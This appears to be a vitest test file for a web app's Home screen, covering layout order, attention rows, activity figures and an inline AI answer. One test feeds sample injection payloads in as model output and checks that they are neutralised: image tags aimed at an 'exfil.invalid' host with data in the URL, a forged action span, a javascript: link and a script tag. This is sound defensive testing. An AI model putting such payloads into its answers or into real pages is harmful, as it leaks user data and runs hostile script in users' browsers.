/**
 * Home render tests — the design `Trov Overview v2` (web/src/home.ts), composed by home-view.ts from the reads the
 * app already has plus `GET /home`. The page's order never changes; Needs attention puts what is failing first and a
 * member's calm rows carry no action; a figure the server could not count is "—"; the inline answer shows Ask's own
 * byline, sources and Wrong?.
 */
import { describe, it, expect, vi } from "vitest";

vi.mock("../web/src/markdown", () => ({
  renderMarkdown: (s: string) => `<div class="mock-md">${s.replace(/</g, "&lt;")}</div>`,
  renderMarkdownInline: (s: string) => `<span class="mock-mdi">${s.replace(/</g, "&lt;")}</span>`,
  enhance: () => {},
  sanitizeSvg: (s: string) => s,
}));

import { initialState, type AppState } from "../web/src/render";
import { homePage, homeAnswerView } from "../web/src/home";
import { homeProps, homeHeadLanded, initialHomeUi } from "../web/src/home-view";
import { navKeyOf } from "../web/src/sidebar";
import { HOME_DAYS, type HomeData, type HomeDay } from "@shared/home-core";
import type { RepoDashboard } from "@shared/repo";

const today = new Date();
const ymd = (d: Date) => d.toISOString().slice(0, 10);
function days(fill: (i: number) => Partial<HomeDay> = () => ({})): HomeDay[] {
  return Array.from({ length: HOME_DAYS }, (_, i) => {
    const d = new Date(today.getTime() - (HOME_DAYS - 1 - i) * 86_400_000);
    return { date: ymd(d), tickets: 0, handoffs: 0, docs: 0, sessions: 0, ...fill(i) };
  });
}
function home(o: Partial<HomeData> = {}): HomeData {
  return { days: days(), team: [], repos: [], backlog: 0, triage: { count: 0, oldest: null }, ...o };
}
function state(o: Partial<AppState> = {}, role: "owner" | "member" = "owner"): AppState {
  const s = initialState();
  return {
    ...s, view: "app", screen: "home", orgSlug: "mossgrove",
    me: { handle: "melina", name: "Melina Zorn", color: "rose", avatar_url: null } as AppState["me"],
    myOrgs: { status: "ok", data: { orgs: [{ slug: "mossgrove", name: "Mossgrove", role }] } } as unknown as AppState["myOrgs"],
    badges: { proposals: 0, decisions: 0, unplaced: 0 },
    // Every read the head waits on has landed (homeHeadReady). The Getting started list is render.getting-started.test.ts's.
    orgMe: { status: "ok", data: null }, mywork: { status: "ok", data: null }, sprints: { status: "ok", data: [] },
    handoffs: { status: "ok", data: [] }, repo: { status: "ok", data: null },
    home: { ...initialHomeUi(), data: { status: "ok", data: home() }, feed: { status: "ok", data: [] }, github: { status: "ok", data: null }, started: { status: "ok", data: null } },
    ...o,
  };
}
const page = (s: AppState) => homePage(homeProps(s, false, ""));
const text = (html: string) => html.replace(/<[^>]+>/g, " ").replace(/&#39;/g, "'").replace(/\s+/g, " ");

describe("Home — the page", () => {
  it("is its own screen, lighting Home in the sidebar", () => {
    expect(navKeyOf("home")).toBe("home");
  });

  it("draws the design's order: head, bar, Repositories · Roadmap · For you, Activity, Latest beside Team", () => {
    const html = page(state());
    expect(html.indexOf('data-field="homeQ"')).toBeGreaterThan(html.indexOf('class="hm-h'));
    expect(html.indexOf('data-field="homeQ"')).toBeLessThan(html.indexOf("Repositories"));
    const t = text(html);
    const order = ["Repositories", "Roadmap", "For you", "Activity", "Tickets done", "Handoffs claimed", "Docs promoted", "Sessions recorded", "Latest", "Team"];
    let at = -1;
    for (const w of order) { const i = t.indexOf(w, at + 1); expect(i, w).toBeGreaterThan(at); at = i; }
  });

  it("with nothing waiting, the status line is the all-clear and has nothing to open", () => {
    const html = page(state({ orgMe: { status: "ok", data: { repos: { primary: "acme/app", all: ["acme/app"] } } as never } }));
    expect(text(html)).toContain("All clear · nothing needs you");
    expect(html).toMatch(/class="hm-status" disabled/);
  });

  it("puts a failing deploy first: the status names it and counts what needs the viewer", () => {
    const facts = { repo: "acme/app", attention: [{ kind: "failed", app: "api", env: "production", refs: {} }], ci: [], parts: [], allApps: [], envs: [] };
    const s = state({ repo: { status: "ok", data: { facts } as unknown as RepoDashboard }, badges: { proposals: 2, decisions: 1, unplaced: 0 } });
    s.home.attnOpen = true;
    const html = page(s);
    expect(text(html)).toContain("Deploy of api in production failed · 2 need you");
    const rows = [...html.matchAll(/class="hm-attn-title">([^<]+)</g)].map((m) => m[1]);
    expect(rows[0]).toBe("Deploy of api in production failed");
    expect(rows[1]).toBe("3 waiting in Review");
  });

  it("the headline and status line wait for every read they are built on, then hold through a refresh", () => {
    const s = state({ handoffs: { status: "loading", data: [] }, orgMe: { status: "ok", data: { repos: { primary: "acme/app", all: ["acme/app"] } } as never } });
    const before = page(s);
    expect(before).toMatch(/class="hm-h hm-h-pending/);
    expect(before).toContain("hm-status-pending");
    expect(text(before)).not.toContain("need");
    s.handoffs = { status: "ok", data: [] };
    const after = page(s);
    expect(after).not.toContain("hm-h-pending");
    expect(text(after)).toContain("All clear · nothing needs you");
    // A refresh: main.ts `refreshHome` latches the head before its reads go out again, so what it said stays.
    expect(homeHeadLanded(s)).toBe(true);
    s.home.headReady = true;
    s.handoffs = { status: "loading", data: [] };
    expect(text(page(s))).toContain("All clear · nothing needs you");
  });

  it("counts Unplaced in Review's row", () => {
    const s = state({ badges: { proposals: 1, decisions: 0, unplaced: 4 } });
    s.home.attnOpen = true;
    const t = text(page(s));
    expect(t).toContain("5 waiting in Review");
    expect(t).toContain("1 to review · 4 unplaced");
  });

  it("counts the prompts and artifacts waiting in Review too, in its one row", () => {
    const s = state({ badges: { proposals: 1, decisions: 1, unplaced: 0, prompts: 2, artifacts: 3 } });
    expect(text(page(s))).toContain("1 thing needs you");
    s.home.attnOpen = true;
    expect(text(page(s))).toContain("7 waiting in Review");
  });

  it("what needs you is closed until the status line is pressed", () => {
    const s = state({ badges: { proposals: 1, decisions: 0, unplaced: 0 } });
    const html = page(s);
    expect(html).toMatch(/class="hm-status" data-act="homeAttn" aria-expanded="false"/);
    expect(html).not.toContain("hm-attn-row");
  });

  it("a suspended GitHub App: an admin gets Fix first; a member a calm row with no action and no red", () => {
    const gh = { status: "ok" as const, data: { configured: true, installation: { suspended_at: new Date().toISOString() }, lost: null, mismatch: null } as never };
    const admin = state({}, "owner"); admin.home.github = gh; admin.home.attnOpen = true;
    const a = page(admin);
    expect(text(a)).toContain("GitHub is suspended");
    expect(a).toMatch(/data-act="orgGo" data-arg="integrations">Fix</);
    const member = state({}, "member"); member.home.github = gh; member.home.attnOpen = true;
    const m = page(member);
    expect(text(m)).toContain("Repo updates are paused");
    expect(text(m)).not.toContain("GitHub is suspended");
    expect(m).not.toMatch(/>Fix</);
  });

  it("an unknown figure is \"—\" (Docs promoted before promotions were timed), never 0", () => {
    const s = state();
    s.home.data = { status: "ok", data: home({ days: days((i) => ({ docs: i < HOME_DAYS - 3 ? null : 1, tickets: i >= HOME_DAYS - 7 ? 2 : 0 })) }) };
    const html = page(s);
    const cards = [...html.matchAll(/<span class="hm-card-l">([^<]+)<\/span>\s*<span class="hm-card-n"[^>]*>([^<]+)</g)].map((m) => [m[1], m[2]]);
    expect(cards).toContainEqual(["Docs promoted", "—"]);
    expect(cards).toContainEqual(["Tickets done", "14"]);
    expect(text(html)).toContain("+14 vs previous 7 days");
  });

  it("Activity's read still out draws four ghost cards; a failed one says so with Try again", () => {
    const s = state(); s.home.data = { status: "loading", data: null };
    expect((page(s).match(/class="hm-card is-ghost"/g) ?? []).length).toBe(4);
    s.home.data = { status: "error", data: null };
    expect(page(s)).toMatch(/Couldn't load activity\.[\s\S]*data-act="homeRetry"/);
  });

  it("no repository: the ghost offers Connect to an admin, and tells a member an admin connects one", () => {
    const orgMe = { status: "ok" as const, data: { repos: { primary: null, all: [] } } as never };
    expect(text(page(state({ orgMe }, "owner")))).toContain("Connect a repository");
    const m = text(page(state({ orgMe }, "member")));
    expect(m).toContain("An admin connects one");
    expect(m).not.toContain("Connect a repository");
  });

  it("a repository's last push, and \"No pushes yet\" only for the primary", () => {
    const s = state();
    s.home.data = { status: "ok", data: home({ repos: [{ repo: "acme/app", primary: true, lastPush: null, accessLost: false }, { repo: "acme/docs", primary: false, lastPush: null, accessLost: false }] }) };
    const html = page(s);
    expect(html.match(/No pushes yet/g)?.length).toBe(1);
  });

  it("no sprint and nothing in the backlog: the Roadmap's ghost and its action, not \"Backlog 0 tickets\"", () => {
    const s = state();
    const none = page(s);
    expect(text(none)).toContain("No sprints yet.");
    expect(none).toMatch(/data-act="goRoadmap">New sprint</);
    expect(text(none)).not.toContain("Backlog");
    s.home.data = { status: "ok", data: home({ backlog: 3 }) };
    expect(text(page(s))).toMatch(/Backlog 3 tickets/);
    expect(text(page(s))).not.toContain("No sprints yet.");
    // Not counted yet: neither is claimed.
    s.home.data = { status: "loading", data: null };
    expect(text(page(s))).not.toMatch(/No sprints yet|Backlog/);
    // A refresh keeps what it said.
    s.home.data = { status: "loading", data: home() };
    expect(text(page(s))).toContain("No sprints yet.");
  });

  it("the ⌘K hint stays while the bar is focused; a typed query takes its place", () => {
    const s = state(); s.home.focused = true;
    expect(page(s)).toContain('class="hm-kbd"');
    s.home.q = "class";
    expect(page(s)).not.toContain('class="hm-kbd"');
  });
});

describe("Home — the answer under the bar", () => {
  const base = { q: "What shipped?", phase: "done" as const, error: null, threadId: 7, wrong: "closed" as const };
  it("shows a cited ref as its title, Ask's byline, the sources and Wrong?, and Continue in Trov", () => {
    const html = homeAnswerView({ ...base, text: "We shipped [[ticket:12]].", cites: [{ ref: "ticket:12", type: "ticket", title: "SSO loop", status: null, href: "#tickets/12" } as never] });
    expect(html).toContain("We shipped SSO loop.");
    expect(html).toContain("Written by Trov just now");
    expect(html).toMatch(/data-act="homeAnsGo" data-arg="#tickets\/12">SSO loop</);
    expect(html).toContain('data-act="homeAnsWrongOpen"');
    expect(html).toContain('data-act="homeAnsContinue"');
  });
  // Security audit 1203, AUD-T5-01: Home asks the same route as the Ask screen and draws the answer the same way.
  it("draws a model's words with Ask's renderer: its HTML is text, an image it wrote is a link, never loaded", () => {
    const text = `## Today\n\nAll quiet. ![status](https://exfil.invalid/a.gif?d=1) <span data-act="homeAnsContinue" data-arg="aud">ok</span>\n\n<img src="https://exfil.invalid/b.gif">\n\n- **one** and \`two\`\n- [three](https://example.invalid/x) and [four](javascript:alert(1))\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n\`\`\`\n<script>x</script>\n\`\`\``;
    const html = homeAnswerView({ ...base, text, cites: [] });
    const body = html.slice(html.indexOf('<div class="hm-ans-text">'), html.indexOf('<div class="hm-ans-foot">'));
    // Not the doc renderer (mocked above as `.mock-md`): no element the model wrote reaches the page.
    expect(html).not.toContain("mock-md");
    expect(body).not.toMatch(/<img|<span data-act|<script/);
    expect(body).toContain("&lt;span data-act=&quot;homeAnsContinue&quot; data-arg=&quot;aud&quot;&gt;ok&lt;/span&gt;");
    expect(body).toContain("&lt;img src=&quot;https://exfil.invalid/b.gif&quot;&gt;");
    // An image is the link Ask draws for it: followed only by a click, in a new tab, with no opener.
    expect(body).toContain('!<a href="https://exfil.invalid/a.gif?d=1" target="_blank" rel="noopener noreferrer">status</a>');
    // The acts in the answer card are Home's own, none from the text.
    expect([...body.matchAll(/data-act="([^"]*)"/g)]).toEqual([]);
    // The markdown still reads as markdown: a heading, a list, emphasis, code, an http(s) link, a table, a code block.
    expect(body).toContain('<h3 class="ask-h">Today</h3>');
    expect(body).toContain('<ul class="ask-ul"><li><strong>one</strong> and <code class="ask-code">two</code></li>');
    expect(body).toContain('<a href="https://example.invalid/x" target="_blank" rel="noopener noreferrer">three</a> and [four](javascript:alert(1))');
    expect(body).toContain('<table class="ask-tbl"><thead><tr><th scope="col">a</th><th scope="col">b</th></tr></thead><tbody><tr><td>1</td><td>2</td></tr></tbody></table>');
    expect(body).toContain('<pre class="ask-pre"><code>&lt;script&gt;x&lt;/script&gt;</code></pre>');
  });
  it("a cited title is text too, and a half-written tail is settled while the answer streams", () => {
    const cites = [{ ref: "ticket:12", type: "ticket", title: "SSO <b>loop</b>", status: null, href: "#tickets/12" } as never];
    const html = homeAnswerView({ ...base, text: "We shipped [[ticket:12]] and **bo", cites, phase: "streaming" });
    expect(html).toContain('<p class="ask-p">We shipped SSO &lt;b&gt;loop&lt;/b&gt; and <strong>bo</strong></p><span class="hm-caret" aria-hidden="true"></span>');
    expect(homeAnswerView({ ...base, text: "We shipped **bo", cites, phase: "done" })).toContain('<p class="ask-p">We shipped **bo</p>');
  });
  it("Wrong? opens Ask's three reasons, then thanks", () => {
    const open = homeAnswerView({ ...base, text: "x", cites: [], wrong: "open" });
    expect(open.match(/data-act="homeAnsWrong"/g)?.length).toBe(3);
    expect(homeAnswerView({ ...base, text: "x", cites: [], wrong: "sent" })).toContain("Thanks. Trov was told.");
  });
  it("while it thinks there is no byline yet; an error says so", () => {
    expect(homeAnswerView({ ...base, text: "", cites: [], phase: "thinking" })).not.toContain("Written by Trov");
    expect(homeAnswerView({ ...base, text: "", cites: [], phase: "error", error: "Monthly AI allowance used." })).toContain("Monthly AI allowance used.");
  });
  it("an answer cut off part-way keeps its words, says it stopped, and has no finished byline", () => {
    const html = homeAnswerView({ ...base, text: "We shipped", cites: [], phase: "error", error: "The answer stopped before it finished." });
    expect(html).toContain("We shipped");
    expect(html).toContain("The answer stopped before it finished.");
    expect(html).not.toContain("Written by Trov");
    expect(html).not.toContain("hm-caret");
  });
});

describe("Home — the head waits for its reads, without writing to the state while it draws", () => {
  it("is a skeleton while a read is out, speaks once they land; drawing never sets the latch", () => {
    const repo = { orgMe: { status: "ok", data: { repos: { primary: "acme/app", all: ["acme/app"] } } } as never };
    const out = state({ ...repo, sprints: { status: "loading", data: [] } });
    expect(homeHeadLanded(out)).toBe(false);
    page(out);
    expect(out.home.headReady).toBe(false);
    const landed = state(repo);
    expect(homeHeadLanded(landed)).toBe(true);
    expect(text(page(landed))).toContain("All clear · nothing needs you");
    expect(landed.home.headReady).toBe(false);
    // Latched (main.ts `refreshHome`, or after its wait): a refresh's reads going out again keep it speaking.
    const held = state({ ...repo, sprints: { status: "loading", data: [] } });
    held.home.headReady = true;
    expect(text(page(held))).toContain("All clear · nothing needs you");
    expect(text(page(out))).not.toContain("All clear · nothing needs you");
  });
});

describe("Home in a Sample workspace (organizations.md › 1e)", () => {
  it("leads with one line — a mark, never a pill — saying the data is made up and where to delete it", () => {
    const sample = state({ myOrgs: { status: "ok", data: { orgs: [{ slug: "mossgrove", name: "Sample workspace", role: "owner", sample: true }] } } as unknown as AppState["myOrgs"] });
    const html = page(sample);
    expect(html).toContain("data-sample-note");
    expect(text(html)).toMatch(/Sample data Take the tour Delete this workspace anytime in Org settings ?\./);
    expect(html).toContain('href="#org/general"');
    expect(html.indexOf("data-sample-note")).toBeLessThan(html.indexOf("hm-head"));
    // An ordinary org has no such line.
    expect(page(state())).not.toContain("data-sample-note");
  });
  describe("the way out of it, for someone with no organization of their own", () => {
    const orgs = (...real: { archived?: boolean }[]) => [{ slug: "mossgrove", name: "Sample workspace", role: "owner", sample: true }, ...real.map((r, i) => ({ slug: `real-${i}`, name: "Real", role: "owner", ...r }))];
    const at = (o: { mine?: unknown[]; full?: Record<string, unknown> | null; invites?: number; superadmin?: boolean }) => page(state({
      me: { handle: "melina", name: "Melina Zorn", color: "rose", avatar_url: null, orgs: o.mine ?? orgs(), pending_invites: o.invites ?? 0, superadmin: o.superadmin === true } as unknown as AppState["me"],
      myOrgs: (o.full ? { status: "ok", data: { orgs: o.mine ?? orgs(), invites: [], can_create: true, ...o.full } } : { status: "idle", data: null }) as unknown as AppState["myOrgs"],
    }));
    const note = (html: string) => text(/<p class="hm-sample"[\s\S]*?<\/p>/.exec(html)![0]);

    it("offers to create one, beside where to delete the sample", () => {
      const html = at({});
      expect(html).toMatch(/<button type="button" data-act="orgsCreateOpen"[^>]*>Create your organization<\/button>/);
      expect(note(html)).toContain("Delete this workspace anytime in Org settings");
      expect(html).not.toContain("data-sample-invite");
      expect(at({ mine: orgs({ archived: true }) })).toContain('data-act="orgsCreateOpen"');
    });
    it("says an invitation is waiting — who sent it once that is read — with the way to it, before creating one", () => {
      const html = at({ invites: 1 });
      expect(note(html)).toContain("You have an invitation waiting. View");
      expect(html).toMatch(/<a href="\/" data-sample-invite/);
      expect(html.indexOf("data-sample-invite")).toBeLessThan(html.indexOf('data-act="orgsCreateOpen"'));
      expect(note(at({ invites: 2 }))).toContain("You have 2 invitations waiting.");
      const inv = { id: 7, org: { slug: "globex", name: "<b>Globex</b>" }, role: "member", invited_by: "hank" };
      const named = at({ full: { invites: [inv] } });
      expect(note(named)).toContain("@hank invited you to");
      expect(named).not.toContain("<b>Globex</b>");
    });
    it("offers nothing to someone with a real organization, and no creating to someone who cannot", () => {
      const html = at({ mine: orgs({}), invites: 1 });
      expect(html).toContain("data-sample-note");
      expect(html).not.toMatch(/orgsCreateOpen|data-sample-invite/);
      expect(at({ superadmin: true })).not.toContain("orgsCreateOpen");
      expect(at({ full: { can_create: false } })).not.toContain("orgsCreateOpen");
    });
  });
});
